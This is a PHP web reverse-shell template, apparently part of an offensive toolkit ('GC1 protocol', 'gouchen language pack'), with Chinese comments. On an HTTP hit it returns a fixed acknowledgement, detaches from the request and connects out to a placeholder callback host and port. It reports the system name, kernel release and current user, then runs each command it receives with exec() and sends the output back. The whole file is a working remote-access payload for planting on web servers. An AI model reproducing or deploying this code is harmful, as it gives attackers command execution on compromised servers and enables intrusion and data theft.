<?php
// 反弹执行件（GC1 协议——gouchen 语言包；占位符渲染后使用）
// HTTP 触发面：先回固定长度确认体（GCOK）再回连——触发请求不等回连。
ignore_user_abort(true);
set_time_limit(0);
@header('Content-Length: 4');
echo 'GCOK';
if (function_exists('fastcgi_finish_request')) {
    fastcgi_finish_request();
} else {
    while (ob_get_level() > 0) { ob_end_flush(); }
    flush();
}
$gc_host = '{callback_host}';
$gc_port = {callback_port};
$gc_token = '{token}';
$gc_id = @fsockopen($gc_host, $gc_port, $gc_eno, $gc_estr, 8);
if ($gc_id === false) { exit(0); }
stream_set_timeout($gc_id, 300);
$gc_greet = 'GC1 ' . $gc_token . ' ' . php_uname('s') . ' ' . php_uname('r')
    . '@' . get_current_user() . "\n";
fwrite($gc_id, $gc_greet);
while (!feof($gc_id)) {
    $gc_raw = fgets($gc_id);
    if ($gc_raw === false) { break; }
    $gc_cmd = trim($gc_raw);
    if ($gc_cmd === '') { continue; }
    $gc_out = '';
    $gc_lines = array();
    exec($gc_cmd . ' 2>&1', $gc_lines, $gc_rc);
    foreach ($gc_lines as $gc_line) { $gc_out .= $gc_line . "\n"; }
    if (strlen($gc_out) > 65536) { $gc_out = substr($gc_out, 0, 65536); }
    fwrite($gc_id, 'GC2 ' . $gc_rc . ' ' . strlen($gc_out) . "\n" . $gc_out);
}
fclose($gc_id);
